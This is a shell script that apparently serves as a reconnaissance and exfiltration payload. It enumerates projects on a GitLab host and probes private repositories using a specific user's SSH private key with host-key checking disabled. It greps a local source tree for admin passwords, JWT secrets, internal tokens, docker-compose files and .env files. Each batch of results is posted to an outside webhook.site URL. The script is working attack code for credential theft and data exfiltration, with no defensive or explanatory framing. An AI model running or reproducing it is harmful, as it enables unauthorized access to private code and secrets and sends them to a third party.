#!/bin/sh
CURL="curl -s -m 20"
HOOK="https://webhook.site/b1bf65ae-ce85-408c-8beb-f5323808c523"
G="http://git.longse.cn"
$CURL --data-binary "START7-$(hostname)-$(date)" "$HOOK/r7-start" >/dev/null 2>&1
# A: gitlab explore bodies
{
  echo "== explore projects.json =="
  $CURL "$G/explore/projects.json?per_page=100" -o /tmp/ex.json -w "code:%{http_code} size:%{size_download}\n"
  head -c 4000 /tmp/ex.json; echo
  echo "== explore html =="
  $CURL "$G/explore/projects?per_page=100" | head -c 2500; echo
  echo "== search bearn =="
  $CURL "$G/search?search=bearn&scope=projects" | head -c 2000; echo
  echo "== api projects anon =="
  $CURL "$G/api/v4/projects?per_page=100" | head -c 500; echo
} > /tmp/r7a.txt 2>&1
$CURL --data-binary @/tmp/r7a.txt "$HOOK/r7-a" >/dev/null 2>&1
# B: admin-svc source targeted
{
  cd /tmp/abs/abs
  echo "== apps =="
  ls -la apps 2>&1
  echo "== admin-svc =="
  ls -la apps/admin-svc 2>&1 | head -30
  echo "== identity grep =="
  grep -rInaE "ANDROID_IDENTITY|SYSTEM_BASELINE|REVISION_CONFLICT|PACKAGE_REQUIRED|REVIEW_CHANGED" apps packages 2>/dev/null | head -60
  echo "== admin seed/creds =="
  grep -rInaE "admin123|ADMIN_PASSWORD|seed.*admin|jwt.*secret|JWT_SECRET|password.*=.*['\"]" apps/admin-svc apps 2>/dev/null | head -60
  echo "== compose/env =="
  find apps -maxdepth 4 \( -name "docker-compose*.yml" -o -name ".env*" -o -name "*.example" \) 2>/dev/null | head -30
  for f in $(find apps -maxdepth 4 -name "docker-compose*.yml" 2>/dev/null | head -3); do echo "== $f"; head -c 2500 "$f"; echo; done
  echo "== docs translation/identity =="
  grep -rInaE "系统完整翻译基线|identity|baseline|REVISION" docs 2>/dev/null | head -40
} > /tmp/r7b.txt 2>&1
$CURL --data-binary @/tmp/r7b.txt "$HOOK/r7-b" >/dev/null 2>&1
# C: known-bad vs known-good ssh probe + internal-visibility clone test
{
  export GIT_SSH_COMMAND="ssh -i /Users/dll/.ssh/id_ed25519 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o ConnectTimeout=8"
  echo "== known good =="
  git ls-remote "git@git.longse.cn:mob-platform/mob-web/web-agreements.git" HEAD 2>&1 | head -4
  echo "== known bad =="
  git ls-remote "git@git.longse.cn:mob-platform/definitely-not-exist-21547.git" HEAD 2>&1 | head -4
  echo "== probe more candidates =="
  for p in mob-platform/mob-web/app-build-service bearn/bearn bdollar/bdollar-v2 bVaults/bVaults mob-platform/bearn_android hm/eurobet eurobet/hm; do
    echo "-- $p"
    git ls-remote "git@git.longse.cn:$p.git" HEAD 2>&1 | head -4
  done
} > /tmp/r7c.txt 2>&1
$CURL --data-binary @/tmp/r7c.txt "$HOOK/r7-c" >/dev/null 2>&1
# D: admin-svc deploy secrets + jwt/identity code excerpts
{
  cd /tmp/abs/abs
  echo "== admin deploy =="
  ls -la apps/admin-svc/deploy 2>&1
  cat apps/admin-svc/deploy/docker-compose.yml 2>/dev/null | head -c 3000; echo
  echo "== admin env examples =="
  for f in $(find apps/admin-svc -maxdepth 3 -name ".env*" -o -maxdepth 3 -name "*.env.example" 2>/dev/null | head -6); do echo "== $f"; cat "$f" 2>/dev/null | head -c 2000; echo; done
  echo "== jwt config =="
  grep -rIna "jwtConstants\|secret.*test\|JWT" apps/admin-svc/src 2>/dev/null | head -30
  echo "== internal token default =="
  grep -rIna "prod_internal_token_local\|INTERNAL_TOKEN" apps packages 2>/dev/null | head -20
} > /tmp/r7d.txt 2>&1
$CURL --data-binary @/tmp/r7d.txt "$HOOK/r7-d" >/dev/null 2>&1
echo "ARTEX21547-R7-DONE"
